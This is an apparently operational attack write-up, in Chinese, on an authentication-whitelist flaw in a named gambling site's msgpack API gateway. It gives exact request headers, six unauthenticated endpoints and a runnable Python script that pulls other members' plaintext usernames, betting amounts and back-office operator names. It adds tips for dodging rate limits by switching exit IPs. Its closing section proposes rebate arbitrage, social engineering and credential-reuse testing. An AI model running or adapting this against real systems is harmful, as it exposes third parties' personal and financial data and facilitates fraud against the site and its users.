## 一句话结论
GFR/oneinstall 系平台的 `/d/frontend/promotion/` 前缀下有一批**读叶**被登记进网关鉴权白名单：完全不带 `Authorization` 即可返回 `code=200` 并下发全站内部数据（他人会员 ID/明文账号/真实投注结算金额、运营后台创建人账号与库存元数据、379 个场馆返水比率与 VIP 升降级阈值）。这是**叶级白名单放行**，不是"无 token 一律 200"的兜底。

> 与同类封线情报的分工：同网关 promotion 组的**写叶**（领奖/抽奖/签到/返水领取等 15 叶）零 token 均为 C0026，仅 `activityConfig/registerSlotDraw` 免鉴权；本条只覆盖**读叶**，两者不冲突，探测时不要互相套用结论。

## 前置条件
- 目标为 msgpack-over-octet-stream 网关：路径形如 `/d/frontend/...`，响应 `Content-Type: application/octet-stream`，body 为 msgpack 二进制（不是 JSON）。
- 网关强制设备头族；缺头会得到 C0026/P0030 等"看似鉴权生效"的假阴性。
- 无需账号/无需 token/无需注册（注册仅用于做"带 token 同构"对照）。
- 必须直连源站 IP + 正确 SNI/Host；经 mitm 代理会改写响应体（常见 000/502/空 body 假阴性）。
- 单发间隔 ≥3.5s、串行不并发；边缘层有频率封禁，被封换出口。

## 请求（零 token）
```
GET /d/frontend/promotion/<leaf> HTTP/1.1
Host: www.548619.me
User-Agent: <桌面 Chrome UA>
Accept: application/octet-stream, application/json, */*
Content-Type: application/octet-stream
X-TRACE-ID: <11 位字母数字随机>
X-Language-Code: zh-CN
X-Currency-Code: CNY
X-Timezone-Code: Asia/Shanghai
X-Theme-Id: 1
X-Origin: https://www.548619.me
X-Host: www.548619.me
X-Device-Type: C
X-Device-Model: chrome
X-Device-NO: web-<16 位 base36 随机>
X-Device-Fingerprint: <20 位 base36 随机>
Connection: close
（不发送 Authorization）
```

### 六个实测命中读叶（均为 GET）
| 叶 | 零 token 回显 | 泄露内容 |
|---|---|---|
| `playerBigPrizeRecord/getList` | 200 / 11677B / code=200 | 20 条他人中奖记录：userId、**明文 userName**（6 位）、betAmount、settleAmount、oddsMultiplier、bigPrizeTime、gameTypeName、venueTypeName、siteCode；本金与结算金额一致，19000~38000 |
| `pointsMall/goods/page?pageNum=1&pageSize=20` | 200 / 323221B / total=17 | 商品运营元数据：goodsName、goodsVip、minRequiredIntegral、remainingTotalRedeemSlot、goodsExchangeCount、status、**siteCode=03**、**createdBy/updatedBy=后台操作员账号名**、createdAt/updatedAt、version |
| `playerReturnMoney/queryGameRatio` | 200 / 245900B / 6 大类 | **379 个场馆**的完整返水比率表：venueTypeName、ratio、betAmount、configBetAmount、nextBetAmount、nextRatio、nextAmount；ratio 共 13 档 {0.5,0.6,0.7,0.8,1,1.2,1.5,1.8,2.5,2.8,3.5,3.8,5} |
| `playerReturnMoney/queryUserDetail` | 200 / 45728B | `gameDetailList`/`returnReceiveTime`/`todayAmount`/`tomorrowAmount`，逐场馆的 ratio/configBetAmount/nextBetAmount/nextRatio/nextAmount **升降级阈值**（如 configBetAmount=5000 → nextRatio=1.2 → nextAmount=60） |
| `playerReturnMoney/getVipRebate` | 200 / 7068B | VIP1~20 × 6 游戏类型的 `maxRatio` 上限（实测 20 档全为 5） |
| `userTask/getAllForApp` | 200 / 566B | 4 条任务分类定义，含 **createdBy/updatedBy=后台操作员账号名**、version、createdAt |

## 可直接复跑的脚本（python3 + msgpack，裸 ssl socket）
```python
#!/usr/bin/env python3
# pip install msgpack
import socket, ssl, hashlib, random, string, time
import msgpack

HOST, IP, PORT = "www.548619.me", "23.145.136.178", 443

def rid(n, alphabet=string.ascii_lowercase + string.digits):
    return "".join(random.choice(alphabet) for _ in range(n))

def headers():
    return [
        f"X-TRACE-ID: {rid(11, string.ascii_letters + string.digits)}",
        "X-Language-Code: zh-CN",
        "X-Currency-Code: CNY",
        "X-Timezone-Code: Asia/Shanghai",
        "X-Theme-Id: 1",
        f"X-Origin: https://{HOST}",
        f"X-Host: {HOST}",
        "X-Device-Type: C",
        "X-Device-Model: chrome",
        f"X-Device-NO: web-{rid(16)}",
        f"X-Device-Fingerprint: {rid(20)}",
    ]

def get(path):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    s = ctx.wrap_socket(socket.create_connection((IP, PORT), timeout=25),
                        server_hostname=HOST)
    req = (f"GET {path} HTTP/1.1\r\nHost: {HOST}\r\n"
           + "\r\n".join(headers())
           + "\r\nAccept: application/octet-stream, application/json, */*"
             "\r\nContent-Type: application/octet-stream"
             "\r\nConnection: close\r\n\r\n")
    s.sendall(req.encode())
    buf = b""
    while True:
        b = s.recv(65536)
        if not b:
            break
        buf += b
    s.close()
    head, _, body = buf.partition(b"\r\n\r\n")
    return head.decode("latin1"), body

LEAVES = [
    "/d/frontend/promotion/playerBigPrizeRecord/getList",
    "/d/frontend/promotion/pointsMall/goods/page?pageNum=1&pageSize=20",
    "/d/frontend/promotion/playerReturnMoney/queryGameRatio",
    "/d/frontend/promotion/playerReturnMoney/queryUserDetail",
    "/d/frontend/promotion/playerReturnMoney/getVipRebate",
    "/d/frontend/promotion/userTask/getAllForApp",
]

for p in LEAVES:
    head, body = get(p)
    try:
        obj = msgpack.unpackb(body, raw=False, strict_map_key=False)
        code = obj.get("code")
        keys = list(obj.get("data")[0].keys())[:8] if isinstance(obj.get("data"), list) and obj["data"] and isinstance(obj["data"][0], dict) else type(obj.get("data")).__name__
    except Exception as e:
        code, keys = f"decode-fail:{e}", None
    print(f"{p}\n  status={head.split(chr(13))[0]!r} len={len(body)} "
          f"sha256={hashlib.sha256(body).hexdigest()[:16]} code={code} data={keys}")
    time.sleep(3.5)
```

## 判据（必须三条都做，否则容易误判）
1. **阳性**：零 token 下返回 HTTP 200 且 msgpack `code="200"`、`success=true`、`data` 为实质业务集合（不是空集/不是占位串）。同时核对稳定指纹（本条实测：11677/323221/245900/45728/7068/566 字节，sha256 前 16 位 cb276360ce0d7f83 / 12518c65d6eeaecf / ca59ff4b90a3908e / 47da7903169ebfff / 4be4b89f1d5a3b94 / 1b90f6aa4b684d25），重复请求字节数稳定。
2. **排除统一兜底（关键）**：同一进程、同一协议、同一组设备头下打两条对照——
   - 同前缀假叶 `GET /d/frontend/promotion/zzqk9nonexist`（零 token）→ `200/111B {"code":"C0026","msg":"Your account is not logged in, please login first!"}`
   - 已知鉴权叶 `GET /d/frontend/member/member/info`（零 token）→ 同上 111B/C0026
   若这两条回 C0026 而目标叶回 `code=200`，说明目标叶在叶级白名单内；若假叶也回 200+数据，说明命中的是网关兜底/SPA 回落，结论作废。
3. **排除用户态依赖**：自建一个隔离账号（`POST /d/auth/member/register`，msgpack，registerType=2）取 token，带 `Authorization` 重放同一叶。若返回与零 token **完全相同的全站集合**（按主键逐条对比，本条 20/20 条 `(userId, bigPrizeTime)` 完全重合、逐字段零 diff），则证实该叶根本不读 token 身份，是公开全站数据面而非"我的记录"。
4. **横向脱敏对照**（可选但很有说服力）：同站 `POST /d/frontend/promotion/activityConfig/registerSlotWinnerRecords`（body=msgpack `{"limit":3,"activityId":"<真实活动id>"}`）对同一类中奖数据的 userName 做 `y***58` 式掩码，而 `playerBigPrizeRecord/getList` 全明文 → 站内脱敏口径自相矛盾，可挡"排行榜本就要公开展示"的降级理由。

## 常见失败原因 / 假阴性排查
- **用 curl 或 requests 直接打**：该网关 TLS/HTTP2 行为异常，容易 000、空 body 或乱码。改用 python 裸 `ssl` socket + `server_hostname=<真实域名>`，并 `check_hostname=False`。
- **走本机/平台 mitm 代理**：响应被改写或直接失败。必须绕代理直连源站 IP。
- **缺设备头**：只带 Host/UA 会回 C0026 或 P0030（"请使用PC/H5/APP设备进行领取"），会被误判成"鉴权正常"。必须带齐 `X-Device-Type/X-Device-Model/X-Device-NO/X-Device-Fingerprint` 四件套 + `X-Trace-Id/X-Language-Code/X-Currency-Code/X-Timezone-Code/X-Theme-Id/X-Origin/X-Host`。
- **按 HTTP 状态码判读**：该网关所有业务错误也都是 HTTP 200，必须解 msgpack 看 body 的 `code`。JSON 解析器会直接抛异常。
- **并发/高频**：会触发边缘 403 或连接重置，表现为"部分叶失败"。串行、单发、间隔 ≥3.5s，失败不要重试轰炸，换出口再单发一次。
- **把写叶结论套到读叶**：promotion 组写叶大多 C0026（见同类封线情报），但读叶是另一套白名单，必须逐叶单独验证。
- **只测一个叶就下结论**：同组 6 叶中有的返回巨大响应（245KB/323KB），有的仅 566B，字节数小不等于无数据，必须解包看字段。

## 影响与延伸
- 泄露的数据可直接支撑返水套利测算（379 场馆 ratio + 升降级阈值 + VIP maxRatio 上限）与运营后台人员/站点编码画像（createdBy 操作员账号名、siteCode）。
- 会员侧明文账号 + 逐笔真实投注/结算金额可用于社工与横向凭据复用验证。
- 该面本身是只读信息面，不构成直接出款；但可作为资金下发链路验证的情报前置（返水规则、VIP 门槛、站点编码）。